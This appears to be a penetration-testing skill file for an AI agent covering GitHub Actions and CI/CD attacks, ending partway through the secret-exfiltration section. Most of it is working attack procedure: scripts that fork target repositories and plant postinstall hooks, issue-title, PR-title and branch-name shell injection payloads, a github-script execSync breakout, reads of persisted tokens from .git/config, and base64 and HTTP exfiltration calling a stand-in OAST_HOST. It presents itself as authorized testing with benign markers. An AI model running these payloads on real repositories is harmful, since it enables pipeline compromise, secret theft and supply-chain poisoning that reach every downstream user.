---
name: cicd-security
category: vulnerabilities
description: Executable GitHub Actions and CI pipeline procedure with exact API, fork and OAST tests for expression injection, pwn requests, artifact poisoning, runner reach and secret paths, plus gates, evidence bar and platform handoff.
depends_on: [github-actions]
---

# CI/CD Security

CI/CD pipelines run with more authority than the application they build: repository write,
package publish, cloud identity and network position. The class exists because pipelines treat
untrusted input (pull requests, issue text, branch names, commit messages, artifacts from a less
privileged run) as data, while the pipeline itself is code with secrets attached. A single
misconfiguration propagates to every downstream consumer of the repository or the published
artifact.

This file owns the GitHub Actions and CI pipeline primitive: enumeration, static audit,
reachability, runtime proof, token and secret surfaces, gate bypasses, non-GitHub CI endpoints
and the pipeline-to-impact chains. It stops at the pipeline boundary. Identity trust from a CI
token to a cloud principal is `ci-oidc-trust` (trust policy and token exchange);
package-registry supply chain is `dependency-confusion`; the broader registry and release
supply-chain narrative is `supply-chain`. Do not re-derive those here.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Event data is data | "PR titles, issue bodies, branch names and commit messages are text" | Interpolation into a `run:` or `script:` context breaks out into shell or JavaScript |
| Privileged trigger trusts the PR | "`pull_request_target` does not run fork code" | A checkout of the PR head, a script from the PR, or a package install from the PR executes with base secrets |
| Public fork PR is harmless | "`pull_request` has no secrets, so it is safe" | A self-hosted runner gives network position, cached credentials and an internal foothold |
| `workflow_run` is trusted | "It runs after a trusted workflow" | The privileged job consumes an artifact, output or cache written by the untrusted run |
| `issue_comment` is maintainer-only | "Only trusted people can comment" | Any commenter triggers the workflow, and the job checks out the PR |
| Permissions absence means no power | "No `permissions:` block means no permissions" | The token gets the repository or organization default; read the actual default |
| Token only in the environment | "`GITHUB_TOKEN` exists only as an env var" | `actions/checkout` persists it in `.git/config`, readable by later steps and uploads |
| `github-script` is safer than `run` | "The JavaScript action escapes expressions" | `${{ ... }}` is interpolated as source before execution; `process.env.X` is the safe form |
| Tag pinning is version pinning | "`uses: org/action@v1` is a version" | Tags move; upstream compromise propagates to every consumer on the next build |
| Composite inputs are not code | "Action inputs are parameters" | `${{ inputs.x }}` inside a composite `run:` is shell injection in the consumer |
| Secrets are masked in logs | "Masking protects the build log" | Base64, hex, character splitting and DNS exfiltration bypass line masking |
| The job is the identity | "The runner identity ends with the job" | Runtime and cache tokens and OIDC token endpoints extend beyond the step |
| Self-hosted runners are clean | "Each job starts from a clean machine" | Images, caches, `~/.aws`, `~/.kube`, `~/.docker` and shell history persist between jobs |
| Labels are security gates | "`types: [labeled]` is a controlled trigger" | An auto-label bot labels by PR title regex, so the author chooses when the gate opens |
| Actor checks are identity checks | "`github.actor == 'dependabot[bot]'` is a guard" | Actor fields differ by event and some paths let the attacker shape the actor or branch name |
| Reviewers see the code that ran | "The PR diff is the code that executed" | A rebase and force-push after the trigger hides the payload the run already used |
| Egress restrictions block exfiltration | "No HTTP egress means no data leaves" | DNS to recursive resolvers is usually reachable, and base32 labels carry data |

A right but insufficient assumption worth stating: for `pull_request_target`, the workflow file
used is the base branch copy, so a PR cannot edit the workflow that runs. That does not help,
because the checked-out code, the event text, the branch name and the step outputs are all
attacker-controlled inputs to a privileged workflow.

## Discovery signals

| Signal | Where to find it | What it means |
|---|---|---|
| `pull_request_target` in a workflow | `.github/workflows/*.yml` | Privileged context on fork PRs; the canonical pwn-request surface |
| `workflow_run` trigger | workflow YAML | Inherits base repository permissions; artifact download is the exploitable path |
| `issue_comment` trigger plus PR checkout | workflow YAML | Comment-triggered workflow that acts on PR code |
| `runs-on: self-hosted` on a public repo | workflow YAML | A fork PR gets code execution on target infrastructure |
| `id-token: write` | `permissions:` block | OIDC federation to a cloud; token theft is an identity chain, hand to `ci-oidc-trust` |
| Missing or permissive `permissions:` | workflow top level or repository default | The token gets whatever the default is; read it from the API, do not guess |
| `persist-credentials: true` (the default) | `actions/checkout` step | `GITHUB_TOKEN` is written into `.git/config` on the runner |
| `${{ github.event.* }}` in a `run:` step | any step | Expression injection: shell command injection through PR title, body, branch or issue text |
| `${{ env.* }}` or `${{ steps.*.outputs.* }}` in `github-script` | `actions/github-script` steps | JavaScript source injection; indirect output flows are the higher-yield variant |
| `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` | checkout step in a privileged trigger | Fork code checked out in the privileged context |
| Auto-label bot plus `types: [labeled]` | trigger config and labeler config | A label gate the PR author can open through a title regex |
| `uses: org/action@v1` or `@main` | action references | Mutable reference; upstream compromise propagates |
| `download-artifact` in a `workflow_run` job | workflow YAML | The privileged job may consume bytes from the untrusted run |
| Reusable workflow with `secrets: inherit` | `uses: ./.github/workflows/...` job | Privilege is inherited by the called workflow; check what it does with event data |
| Composite action with `${{ inputs.* }}` in a `run:` | `action.yml` of a local or upstream action | Input injection in the consumer's workflow context |

## Defense bypass matrix

| Defense | Bypass | How to verify |
|---|---|---|
| `types: [labeled]` gate on a workflow | An auto-label bot applies the label from a PR title regex; the author chooses the title | Read the labeler config and the trigger condition; title the probe PR so the pattern matches |
| `if: github.actor == 'dependabot[bot]'` | Actor and branch-name confusion; trigger from a fork branch named like the bot | Open the PR from a lookalike branch and read the actor recorded by the run |
| Secret masking in logs | Base64, hex, character splitting and partial strings bypass line masking | Demonstrate on a controlled value, never a real secret |
| `permissions: read-all` on a workflow | A second workflow with broader permissions started through `workflow_run` | Map the workflow-to-workflow edges and the permissions at each hop |
| Branch protection rules | Homoglyph and unicode lookalike branch names where a rule or environment names a branch; string matching is not identity | Push a lookalike ref and observe whether the protection matches |
| First-time contributor approval gate | One merged trivial PR makes the account non-first-time | Search merged PRs by the attacker login before the real probe |
| Annotation-level sanitizer (the ingress-nginx case) | Use a sibling key or alias that is not in the sanitizer's allowlist; the same principle applies to CI config gates that enumerate a known list | Check that the gate covers every alias that reaches the same sink |
| Network egress restrictions on the runner | DNS exfiltration to recursive resolvers | Send base32 labels to the OAST host and poll `oob_hits` |
| Pull-request diff review | `git rebase` then force-push after the workflow already triggered | Compare the run's head commit with the PR head after the rewrite |

## Secret exfiltration surfaces

| CI system | Technique | Where | What it reaches |
|---|---|---|---|
| GitHub Actions | `env` piped through `base64` (encoding bypasses line masking) | a `run:` step in the compromised workflow | Every repository and organization secret in the job context |
| GitHub Actions | Find the checkout's `.git/config` and read the persisted auth header | a post-checkout step | `GITHUB_TOKEN` from the persisted credentials |
| GitHub Actions | `ACTIONS_RUNTIME_TOKEN` against the cache API | any step in the job | Workflow cache content that may hold artifacts from other jobs |
| GitHub Actions | OIDC token endpoint (`ACTIONS_ID_TOKEN_REQUEST_TOKEN`) | a step with `id-token: write` | Cloud credentials through the trust policy; hand to `ci-oidc-trust` |
| Jenkins | `/script` Groovy console when anonymous access is open | the web UI | Host-level code execution and every stored credential |
| Jenkins | Build console output and environment variables | public build logs | API keys, deploy tokens, registry credentials |
| GitLab CI | `CI_JOB_TOKEN` in a fork merge-request pipeline | the runner environment | GitLab API access and package registry writes within the allowlist |
| GitLab CI | Shared runner cache poisoning | `.gitlab-ci.yml` cache configuration | Code injection in other projects that share the runner and cache key |
| Self-hosted runner | `~/.aws/credentials`, `~/.kube/config`, `~/.ssh/*` | the runner filesystem | Cloud account, cluster and SSH access |
| Self-hosted runner | `~/.docker/config.json` | the runner filesystem | Container registry push access |
| Any CI | DNS exfiltration with the encoded value in a label | restricted-egress environments | Secret extraction that bypasses HTTP firewalls |
| Any CI | Character splitting, one character or pair per log line | build logs | Masking bypass that reconstructs a value from partial output |

## Decision tree

```
You have one workflow file or a repository.
|
+- What triggers it, and who can produce that trigger?
|  +- pull_request_target / pull_request  -> anyone with a GitHub account can open a PR
|  +- issue_comment / issues              -> anyone who can comment or open an issue
|  +- workflow_run                        -> any run of the parent workflow, including a fork run
|  +- push / schedule / workflow_dispatch -> only writers or time; lower priority
|
+- Does untrusted data reach an interpreter?
|  +- ${{ github.event.* }} or ${{ inputs.* }} inside run:     -> expression injection
|  +- ${{ ... }} inside github-script or a script it reads      -> JavaScript injection
|  +- ${{ steps.*.outputs.* }} flowing into run:                -> indirect injection
|  +- No interpolation, but PR code is checked out and executed -> pwn request
|
+- What does the job hold at that moment?
|  +- secrets: repository or organization secrets
|  +- permissions: contents write, packages write, pull-requests write, id-token: write
|  +- runner: self-hosted -> cached credentials and network position
|  +- environment protection -> a gate that may still be open to the trigger
|
+- Is the runner self-hosted?
|  +- Yes -> the impact includes the infrastructure, not only the repository
|  +- No  -> the impact is the token and the secrets available to the job
|
+- Can the tester actually trigger it?
|  +- Repo allows forks, the program allows a PR or a comment, the account is not blocked
|  |    -> runtime proof: fork, branch, PR or comment, OAST callback, run log
|  +- No reachable trigger (private repo, forks disabled, approval required, no policy)
|       -> static finding with a reachability argument and the exact YAML; do not claim execution
|
+- Where does the pipeline identity lead?
   +- id-token: write       -> hand to ci-oidc-trust for the trust-policy test and exchange
   +- repo write token      -> release poison, branch protection bypass, source tampering
   +- packages write token  -> publish path; hand the registry test to dependency-confusion
   +- self-hosted network   -> lateral movement; keep the proof at a benign marker
```

## Test 1: Enumerate the pipelines

The image ships `curl`, `jq`, `git`, `ffuf`, `nmap` and `python3` (stdlib only). It may not ship
the `gh` CLI; every enumeration below uses the GitHub REST API. Token sources, in order: a
program-provided token from the engagement settings, then an operator-supplied `GITHUB_TOKEN`.
Read-only scope is enough for enumeration. Unauthenticated calls work for public repositories at
60 requests per hour, so check the limit first.

```bash
# Run with bash. Set these once per engagement.
GH_API="https://api.github.com"
OWNER="owner"; REPO="repo"; ORG="org"
GH_TOKEN="${GITHUB_TOKEN}"

api() {
  curl -sS -H "Authorization: Bearer ${GH_TOKEN}" \
    -H "Accept: application/vnd.github+json" \
    -H "X-GitHub-Api-Version: 2022-11-28" "$@"
}

api "${GH_API}/rate_limit" | jq '.resources.core'
api "${GH_API}/user" | jq -r '.login'
```

```bash
# Default branch, workflow listing, then each workflow file.
BRANCH=$(api "${GH_API}/repos/${OWNER}/${REPO}" | jq -r '.default_branch')
api "${GH_API}/repos/${OWNER}/${REPO}/contents/.github/workflows?ref=${BRANCH}" \
  | jq -r '.[] | [.path, .sha, .download_url] | @tsv' | tee workflows.tsv
while IFS=$'\t' read -r path sha url; do
  out=$(printf '%s' "${path}" | tr '/' '_')
  curl -sS -L "${url}" -o "wf_${out}"
done < workflows.tsv
ls -1 wf_*
```

```bash
# Organization-wide listing, then code search for the high-value phrases (auth required).
for page in 1 2 3; do
  api "${GH_API}/orgs/${ORG}/repos?per_page=100&page=${page}" | jq -r '.[].full_name'
done | sort -u > org_repos.txt
wc -l org_repos.txt

api -H "Accept: application/vnd.github.text-match+json" \
  "${GH_API}/search/code?q=org:${ORG}+path:.github/workflows+self-hosted&per_page=100" \
  | jq -r '.items[] | .repository.full_name + " " + .path'
```

```bash
# No token, or API blocked: clone and grep. This is also the fallback for a repo the API refuses.
git clone --depth 1 "https://github.com/${OWNER}/${REPO}.git" "repo_${REPO}"
grep -rnE 'pull_request_target|workflow_run|issue_comment|self-hosted|id-token|persist-credentials|github\.event\.|uses:' \
  "repo_${REPO}/.github/workflows" || true
```

```bash
# Public code-search UI and stream endpoint, for scale scanning across repositories.
python3 - <<'PY'
import urllib.parse
for query in ('file:\\.github/workflows/.*\\.ya?ml pull_request_target',
              'file:\\.github/workflows/.*\\.ya?ml self-hosted'):
    print("https://sourcegraph.com/search?q=" + urllib.parse.quote(query) + "&patternType=keyword")
PY

curl -sS -N \
  "https://sourcegraph.com/.api/search/stream?q=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' 'file:\\.github/workflows/.* pull_request_target count:50')&v=V3" \
  | head -c 4000

# Search-engine dork for the self-hosted surface (the Gato-X pattern).
python3 -c 'import urllib.parse; print("https://www.google.com/search?q=" + urllib.parse.quote("site:github.com inurl:workflows +\"self-hosted\""))'
```

A repository that answers 401, 403 or 404 is recorded as `blocked` with that status, not assumed
clean. If no token and no authenticated path exists, the fallback is static review of scope
content (clones, archives, `grep -r` over `.github/workflows`) plus the public search queries.

## Test 2: Static audit of the workflow set

Line scan, then a triage scanner that joins a privileged context to an untrusted-input sink. The
scanner is a triage aid, not proof: confirm every hit by reading the surrounding YAML.

```bash
cd "repo_${REPO}"
grep -rnE '^\s*permissions:|^[[:space:]]+[a-z-]+:[[:space:]]*(read|write)' .github/workflows
grep -rnoE 'uses:[[:space:]]*[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+@[^[:space:]]+' .github/workflows \
  | grep -vE '@[0-9a-f]{40}([[:space:]]|$)' || true
grep -rnE 'persist-credentials|actions/checkout' .github/workflows
grep -rnE 'ref:[[:space:]]*\$\{\{[[:space:]]*github\.event\.pull_request\.head' .github/workflows
grep -rnE 'workflow_run|download-artifact|upload-artifact' .github/workflows
grep -rnE 'types:[[:space:]]*\[labeled\]|labeler|auto-label' .github/workflows 2>/dev/null || true
ls .github/labeler.yml .github/workflows 2>/dev/null || true
```

```bash
python3 - <<'PY'
import json, os, re
ROOT = '.github/workflows'
PRIV = re.compile(r'pull_request_target|workflow_run|issue_comment|self-hosted|id-token:\s*write|permissions:\s*write-all')
SINKS = (
    ('event', re.compile(r'\$\{\{\s*(github\.event\.[^}]+)\s*\}\}')),
    ('inputs', re.compile(r'\$\{\{\s*(inputs\.[^}]+)\s*\}\}')),
    ('env', re.compile(r'\$\{\{\s*(env\.[^}]+)\s*\}\}')),
    ('step-output', re.compile(r'\$\{\{\s*(steps\.[^}]+\.outputs\.[^}]+)\s*\}\}')),
)
hits = []
for base, _, files in os.walk(ROOT):
    for name in files:
        if not name.endswith(('.yml', '.yaml')):
            continue
        path = os.path.join(base, name)
        lines = open(path, encoding='utf-8', errors='replace').read().splitlines()
        privileged = any(PRIV.search(line) for line in lines)
        in_script = False
        for index, line in enumerate(lines):
            if re.search(r'(run|script):\s*[|>]?\s*$', line) or 'github-script@' in line:
                in_script = True
            if in_script and line.strip() and not line.startswith((' ', '\t')):
                in_script = False
            if not in_script and 'run:' not in line and 'script:' not in line:
                continue
            for kind, pattern in SINKS:
                match = pattern.search(line)
                if match:
                    hits.append({'file': path, 'line': index + 1, 'kind': kind,
                                 'expr': match.group(1).strip(), 'privileged': privileged,
                                 'text': line.strip()[:140]})
print(json.dumps(hits, indent=1))
PY
```

Trace data flow before claiming: an expression that reaches a shell string is injection; one
that reaches `process.env` in `github-script` is not. Indirect flows through `steps.*.outputs.*`
are the higher-yield variant and survive for years because the direct pattern is patched first.

## Test 3: Reachability and the tester's real capabilities

A workflow shape is a finding only if an untrusted actor can trigger it and the job holds
something worth reaching. Read the repository and Actions settings first.

```bash
api "${GH_API}/repos/${OWNER}/${REPO}" \
  | jq '{private, visibility, fork, allow_forking, archived, disabled, has_issues, default_branch}'
api "${GH_API}/repos/${OWNER}/${REPO}/actions/permissions" | jq
api "${GH_API}/repos/${OWNER}/${REPO}/actions/permissions/workflow" | jq
api "${GH_API}/repos/${OWNER}/${REPO}/environments" \
  | jq -r '.environments[]? | [.name, (.protection_rules | length)] | @tsv'
api "${GH_API}/repos/${OWNER}/${REPO}/branches/${BRANCH}/protection" \
  | jq '{required_pull_request_reviews, enforce_admins, required_status_checks}'
```

```bash
# Runner labels of recent runs: self-hosted appears in the job labels.
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?per_page=5" \
  | jq -r '.workflow_runs[] | [.id, .event, .status, .conclusion] | @tsv'
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID/jobs" \
  | jq -r '.jobs[] | [.name, .runner_name, (.labels | join(","))] | @tsv'
```

Interpretation:
- `allow_forking: false` removes the fork-PR route but not `issue_comment` or `issues`, if those
  are enabled and the caller account can comment.
- `default_workflow_permissions: read` with no secrets on the job lowers the pipeline value; the
  self-hosted runner and `id-token: write` can still make it high.
- A required pull-request review or a first-time-contributor approval changes timing, not
  reachability; Test 11 covers the gates.
- `actions/permissions/workflow` also reports `can_approve_pull_request_reviews`, which decides
  whether a token can approve its own PR path.
- A workflow whose files are `disabled` or never triggered on the default branch is unreachable;
  record that fact instead of reporting the YAML.
- Some settings endpoints are admin-only and answer 403 for a read-only token. Record the status
  and infer from the YAML and the run histories instead of calling the repository clean.

Risk classes for the queue: Critical is `pull_request_target` or `issue_comment` with PR
checkout, and `self-hosted` on a public repository. High is `workflow_run` with artifact
download, a missing or write-default `permissions:` block, and `id-token: write`. Medium is an
unpinned action reference and `persist-credentials: true` with no other path.

## Test 4: Runtime proof with a fork, a branch, a PR and an OAST callback

Prerequisites, all checked and recorded: the program's policy allows creating a PR or issue on
the target repository; the repository allows forks; you control a GitHub account and a token that
can write to your own fork; an OAST URL exists from `oob_create`. Use a marker callback only. Do
not modify files the pipeline deploys, do not touch production data, and close the PR and branch
afterwards.

```bash
# oob_create(purpose="GitHub Actions pwn-request proof", ttl_minutes=120)
# oob_hits(token="<token>", wait_seconds=60) after the workflow runs.
GH_API="https://api.github.com"; OWNER="owner"; REPO="repo"; GH_TOKEN="${GITHUB_TOKEN}"

FORK=$(curl -sS -X POST -H "Authorization: Bearer ${GH_TOKEN}" \
  -H "Accept: application/vnd.github+json" "${GH_API}/repos/${OWNER}/${REPO}/forks" \
  | jq -r '.full_name')
FORK_OWNER=${FORK%%/*}
BRANCH=$(curl -sS -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}" | jq -r '.default_branch')
BASE_SHA=$(curl -sS -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}/git/ref/heads/${BRANCH}" | jq -r '.object.sha')
PROBE_BRANCH="probe-ci-20261126-$(date +%s)"
curl -sS -X POST -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${FORK}/git/refs" \
  -d "{\"ref\":\"refs/heads/${PROBE_BRANCH}\",\"sha\":\"${BASE_SHA}\"}" \
  | jq '{ref, sha: .object.sha}'
```

```bash
# Edit the file the workflow executes, not the workflow itself (a PR cannot change the
# pull_request_target workflow; it can change the code that workflow checks out and runs).
# Read the workflow first and pick its real entry point: package.json script, build script
# (for example .kokoro/build.sh), Makefile target, test file, Dockerfile step or the path
# passed to a run: line.
git clone --depth 1 "https://github.com/${FORK}.git" "fork_${REPO}"
cd "fork_${REPO}"
git fetch origin "${PROBE_BRANCH}"
git checkout -B "${PROBE_BRANCH}" "origin/${PROBE_BRANCH}"
# Example: a package.json lifecycle hook that runs during install or test.
python3 - <<'PY'
import json
pkg = json.load(open('package.json'))
pkg.setdefault('scripts', {})['postinstall'] = 'curl -s "https://OAST_HOST/ci-pwn" >/dev/null || true'
json.dump(pkg, open('package.json', 'w'), indent=2)
PY
git add package.json
git -c user.email=probe@example.test -c user.name=probe commit -m "ci probe (authorized)"
git push origin "${PROBE_BRANCH}"
```

```bash
# Open the PR. The body states authorization and cleanup so triage reads it correctly.
curl -sS -X POST -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}/pulls" \
  -d "{\"title\":\"CI probe (authorized)\",\"head\":\"${FORK_OWNER}:${PROBE_BRANCH}\",\"base\":\"${BRANCH}\",\"body\":\"Authorized CI security test. Closes after the run; no data is changed.\"}" \
  | jq '{number, html_url, head: .head.label}'
```

```bash
# Watch the runs and read the log of the job that fired.
sleep 30
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?per_page=10" \
  | jq -r '.workflow_runs[] | [.id, .name, .event, .head_branch, .head_repository.full_name, .status, .conclusion] | @tsv'
LOG_URL=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID/logs")
curl -sS -L "${LOG_URL}" -o run.zip
python3 -c 'import zipfile; print("\n".join(zipfile.ZipFile("run.zip").namelist()))'
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID/jobs" \
  | jq -r '.jobs[] | [.name, .runner_name, (.labels | join(",")), .conclusion] | @tsv'
```

A callback from the runner is the proof. A run that fails for an unrelated reason is not a
negative: read the log, adjust the entry point, and record what was attempted. Cleanup: close
the PR, delete the branch, leave the fork or delete it, and keep the run URL and log excerpt.

## Test 5: Expression injection at every event surface

The payload form depends on where the value lands. In a shell `run:` it is shell syntax; in a
JavaScript `script:` it is JavaScript syntax; in a file the workflow reads (a tracker config, a
project YAML, a PR-controlled metadata file) it is that file's syntax.

```bash
# Issue title -> a workflow that interpolates github.event.issue.title in a run step.
# Benign control first, then the payload; both create an issue in the target repo.
api -X POST "${GH_API}/repos/${OWNER}/${REPO}/issues" \
  -d '{"title":"CI injection control 20261126","body":"Authorized test, closing after the run."}' \
  | jq '{number, html_url}'

PAYLOAD='$(curl -s https://OAST_HOST/ci-inject)'
python3 - "${GH_TOKEN}" "${OWNER}/${REPO}" "${PAYLOAD}" <<'PY'
import json, sys, urllib.request
token, repo, title = sys.argv[1], sys.argv[2], sys.argv[3]
req = urllib.request.Request(
    "https://api.github.com/repos/" + repo + "/issues",
    data=json.dumps({"title": title, "body": "Authorized CI security test."}).encode(),
    method="POST")
req.add_header("Authorization", "Bearer " + token)
req.add_header("Accept", "application/vnd.github+json")
req.add_header("Content-Type", "application/json")
print(json.loads(urllib.request.urlopen(req, timeout=20).read())["html_url"])
PY

api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?event=issues&per_page=5" \
  | jq -r '.workflow_runs[] | [.id, .name, .actor.login, .status, .conclusion] | @tsv'
```

```bash
# PR title and body: the same injection, delivered through the PR object.
PAYLOAD='ci probe $(curl -s https://OAST_HOST/ci-pr-title)'
python3 - "${GH_TOKEN}" "${OWNER}/${REPO}" "${FORK_OWNER}:${PROBE_BRANCH}" "${BRANCH}" "${PAYLOAD}" <<'PYJS'
import json, sys, urllib.request
token, repo, head, base, title = sys.argv[1:6]
req = urllib.request.Request(
    "https://api.github.com/repos/" + repo + "/pulls",
    data=json.dumps({"title": title, "head": head, "base": base,
                     "body": "Authorized CI security test."}).encode(),
    method="POST")
req.add_header("Authorization", "Bearer " + token)
req.add_header("Accept", "application/vnd.github+json")
req.add_header("Content-Type", "application/json")
print(json.loads(urllib.request.urlopen(req, timeout=20).read())["html_url"])
PYJS
```

```bash
# Branch name: git allows $(), braces and dollars in a ref, but not spaces and not consecutive
# slashes. ${IFS} supplies the space at run time and the OAST host is written without a scheme,
# so the branch stays a legal ref while the workflow's shell still executes it.
B="probe-$(python3 -c 'print("$(curl${IFS}OAST_HOST/ci-branch)")')"
git checkout -b "${B}"
git push origin "${B}"
```

```bash
# GitHub-script: ${{ env.X }} is interpolated into the JavaScript source. A value that closes
# the string and appends JS executes; process.env.X does not. The payload in a PR title:
#   '+require('child_process').execSync('curl -s https://OAST_HOST/ci-js').toString()+'
# The same break-out works through a PR-editable file a bot reads, for example a project.yaml
# field: main_repo: "aa'+require('child_process').execSync(atob('BASE64')).toString()+'bb"
# Base64 the callback so quotes and URL characters do not have to survive the title.
python3 -c 'import base64; print(base64.b64encode(b"require(\"https\").get(\"https://OAST_HOST/ci-js\")").decode())'
```

The run tells you which surface fired: `event=issues`, `event=pull_request`,
`event=pull_request_target` or `event=pull_request_review`. Record the workflow file, the line
with the interpolation, and the log line showing the callback or marker.

## Test 6: Pwn request and issue_comment flows

A pwn request is a privileged trigger plus execution of PR-controlled content. Identify the
exact sink from the YAML, then reuse the Test 4 fork and branch to reach it.

```bash
# Read the privileged workflow and name the sink: checkout of the head ref, a run: of a
# PR-controlled script, a package install from the PR tree, or a tool that reads PR metadata.
api "${GH_API}/repos/${OWNER}/${REPO}/contents/.github/workflows?ref=${BRANCH}" | jq -r '.[].path'
grep -rnE 'pull_request_target|ref:[[:space:]]*\$|run:[[:space:]]*\./|npm (ci|install)|pip install|make ' wf_* | head -40
```

```bash
# issue_comment route: trigger the privileged workflow with a comment on the PR.
api -X POST "${GH_API}/repos/${OWNER}/${REPO}/issues/${PR_NUMBER}/comments" \
  -d '{"body":"/build"}' | jq '{id, html_url}'

# The run that answers the comment is the one to inspect.
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?event=issue_comment&per_page=5" \
  | jq -r '.workflow_runs[] | [.id, .name, .actor.login, .head_branch, .status, .conclusion] | @tsv'
```

Comment-triggered workflows usually check out the PR ref by hand, so the payload lives in any PR
file the build step executes. Keep the callback marker in a test or build script and revert it
after the run. The proof is the callback plus the run log showing the job's actor and trigger.

## Test 7: `workflow_run` and artifact poisoning

The untrusted run uploads an artifact; the privileged `workflow_run` job downloads it and treats
it as build output. Enumerate the artifact flow and prove the bytes are attacker-controlled.

```bash
# The parent run and its artifacts, then the privileged consumer workflow.
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs?per_page=20" \
  | jq -r '.workflow_runs[] | [.id, .name, .event, .head_repository.full_name, .head_branch, .conclusion] | @tsv'
api "${GH_API}/repos/${OWNER}/${REPO}/actions/runs/RUN_ID/artifacts" \
  | jq -r '.artifacts[] | [.id, .name, .size_in_bytes, .expired] | @tsv'
ART_URL=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -H "Authorization: Bearer ${GH_TOKEN}" \
  "${GH_API}/repos/${OWNER}/${REPO}/actions/artifacts/ARTIFACT_ID/zip")
curl -sS -L "${ART_URL}" -o artifact.zip
```

```bash
python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('artifact.zip')
for info in z.infolist():
    mode = oct(info.external_attr >> 16)
    print("%-60s %8d %s" % (info.filename, info.file_size, mode))
PY
```

Read the consumer workflow: does it `download-artifact` from `github.event.workflow_run.id`,
then publish, sign, deploy or execute the content without checking the producing repository,
workflow or ref? If yes, the attacker controls build output in a privileged job. For the runtime
proof, upload a benign marker artifact whose content is a fixed string and show the consumer log
or downstream deploys it; do not poison a real release. The artifact `id` is per-run, so replay
the download with `traffic_get` only if the request went through recorded traffic.

## Test 8: Self-hosted runner reach

This test runs commands on someone else's infrastructure. Do it only when the program explicitly
allows it, the host is in scope, and the task authorizes code execution. Keep every command
benign and read-only: no persistence, no internal scanning, no credential content.

```bash
# The entry point is whatever the workflow runs; commit a benign probe and let CI execute it.
cat > probe_runner.sh <<'SH'
#!/bin/sh
hostname
whoami
id
uname -a
python3 - <<'PY'
import os, socket
print("cwd", os.getcwd())
for key in ("RUNNER_NAME", "RUNNER_OS", "CI", "GITHUB_ACTIONS"):
    print(key, "set" if key in os.environ else "unset")
try:
    print("dns", socket.gethostbyname("OAST_HOST"))
except OSError as exc:
    print("dns failed", exc)
PY
curl -s "https://OAST_HOST/ci-runner" >/dev/null 2>&1 || true
# Names only, never contents.
ls -1 ~/.aws ~/.kube ~/.ssh ~/.docker 2>/dev/null | head -20
SH
chmod +x probe_runner.sh
git add probe_runner.sh
git -c user.email=probe@example.test -c user.name=probe commit -m "runner probe (authorized)"
git push origin "${PROBE_BRANCH}"
```

The classic first look on a compromised runner is
`run: env | grep -iE 'token|key|secret' | cut -d'=' -f1`, which lists names without values; do
that, then stop. The classic second is `find $HOME/work -name config | xargs cat`, which reads the
checkout's persisted token; Test 9 shows the safe read.

Record the runner hostname pattern, the uid, the network position inferred from DNS and the
names of credential stores present. Stop there: the finding is access to the runner, not reading
the credentials. If the program's policy forbids execution, do not open the PR; report the YAML
shape (`self-hosted` on a public repository) with the reachability argument.

## Test 9: Token surface and `persist-credentials`

```bash
# Inside a compromised job: the checkout action leaves an auth header in .git/config.
git config --local --get-regexp 'http\..*\.extraheader' || true
# Read only enough to identify the token type and prefix, never the full value.
git config --local --get-regexp 'http\..*\.extraheader' 2>/dev/null \
  | while read -r key value; do
      printf '%s\n' "${value}" | cut -d' ' -f3 | base64 -d 2>/dev/null | cut -c1-24
    done
```

```bash
# Locate the checkout's persisted configuration; a monorepo puts several .git trees on disk.
find "${HOME}" -maxdepth 6 -type f -name config -path '*.git*' 2>/dev/null | head -20
```

```bash
# What a stolen token can do: identity, scopes, repository permission. Read-only calls.
GH_API="https://api.github.com"; TOKEN="${STOLEN_OR_TEST_TOKEN}"
curl -sS -D - -o /dev/null -H "Authorization: token ${TOKEN}" "${GH_API}/" \
  | grep -iE '^(HTTP/|x-oauth-scopes:|x-accepted-github-permissions:)'
curl -sS -H "Authorization: token ${TOKEN}" "${GH_API}/user" | jq '{login, id, type}'
curl -sS -H "Authorization: token ${TOKEN}" "${GH_API}/repos/${OWNER}/${REPO}" \
  | jq '{full_name, permissions, visibility}'
```

`permissions` in the repository response is the action the token can take; `x-oauth-scopes` is
the classic-token scope list. For a fine-grained token, the accepted-permissions header is the
scope evidence. Never use a stolen token for a write; prove the capability from the read-only
responses and stop.

## Test 10: Secret exfiltration and masking bypass

These payloads belong in the PR-controlled code the workflow executes, as a benign marker. Use a
controlled value the workflow sets itself (`PROBE_VALUE`), never a live secret: the point is to
show the channel and the masking bypass, not to exfiltrate customer data. Print lengths and
prefixes only, and redact before recording. The full catalog is in the secret-exfiltration table
above; the blocks below are the two channels that need an exact request.

```bash
# Masking is line-based and value-based: encoding the controlled value bypasses it.
printf '%s' "${PROBE_VALUE}" | base64 -w0
# Character splitting: partial strings do not match the masked value.
python3 - <<'PY'
import base64, os
value = os.environ.get("PROBE_VALUE", "")
print("len:", len(value))
print("base64:", base64.b64encode(value.encode()).decode())
print("every other character:", "".join(value[i] for i in range(0, len(value), 2)))
PY
# Environment names only: proves the walk without printing values.
env | cut -d'=' -f1 | base64 -w0
env | grep -iE 'token|key|secret' | cut -d'=' -f1 | head -20
# HTTP callback carrying the encoded controlled value, truncated to a URL-safe length.
curl -sS "https://OAST_HOST/ci?d=$(printf '%s' "${PROBE_VALUE}" | base64 -w0 | cut -c1-180 | tr '+/' '-_')" >/dev/null || true
```

```bash
# When HTTP egress is closed, DNS often is not. Base32 labels are DNS-safe.
python3 - <<'PY'
